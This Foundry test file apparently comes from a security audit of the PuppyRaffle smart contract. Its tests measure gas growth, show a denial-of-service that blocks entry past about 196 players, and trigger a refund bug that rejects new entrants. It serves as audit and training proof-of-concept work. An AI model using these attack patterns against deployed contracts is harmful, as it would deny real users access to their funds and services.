// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";
import {ReentrantAttacker} from "../src/ReentrantAttacker.sol";

contract TestDoSAttack is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 25e18;
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );
    }

    function test_gas_costs() public {
        // Loop over 100 individual entrants and see gas cost difference between entrant 10 and 100
        for (uint256 i; i < 100; i++) {
            address[] memory players = new address[](1);
            players[0] = address(i);

            if(i == 10 || i == 99) {
                uint256 gasStart = gasleft();

                puppyRaffle.enterRaffle{ value: entranceFee }(players);

                uint256 gasEnd = gasleft();
                uint256 gasUsed = gasStart - gasEnd;

                console2.log('Player ', i);
                console2.log('Gas used:', gasUsed);
            } else {
                puppyRaffle.enterRaffle{ value: entranceFee }(players);
            }
        }
    }

    function test_dos_attack() public {
        // Loop over 197 entrants
        // ETH tx gas limit is approx 16.77M; entrant 196's gas is approx 16.03M
        // Entrant 197 is denied entry because the gas cost is > tx gas limit
        for (uint256 i; i < 197; i++) {
            address[] memory players = new address[](1);
            players[0] = address(i);

            if(i == 195) {
                uint256 gasStart = gasleft();

                puppyRaffle.enterRaffle{ value: entranceFee }(players);

                uint256 gasEnd = gasleft();
                uint256 gasUsed = gasStart - gasEnd;

                console2.log('Player ', i + 1);
                console2.log('Gas used:', gasUsed);
            } else if(i == 196) {
                vm.expectRevert();
                puppyRaffle.enterRaffle{ value: entranceFee }(players);
            } else {
                puppyRaffle.enterRaffle{ value: entranceFee }(players);
            }
        }
    }

    function test_double_refund_attack() public {
        // Setup raffle with 4 players
        address[] memory players = new address[](4);
        players[0] = address(1);
        players[1] = address(2);
        players[2] = address(3);
        players[3] = address(4);
        puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);

        // Refund first 2 players
        vm.prank(players[0]);
        puppyRaffle.refund(0);
        assertEq(puppyRaffle.players(0), address(0));

        vm.prank(players[1]);
        puppyRaffle.refund(1);
        assertEq(puppyRaffle.players(1), address(0));

        // Verify adding a legit new player fails
        address[] memory newPlayer = new address[](1);
        newPlayer[0] = address(5);

        vm.expectRevert("PuppyRaffle: Duplicate player");
        puppyRaffle.enterRaffle{ value: entranceFee }(newPlayer);
    }
}
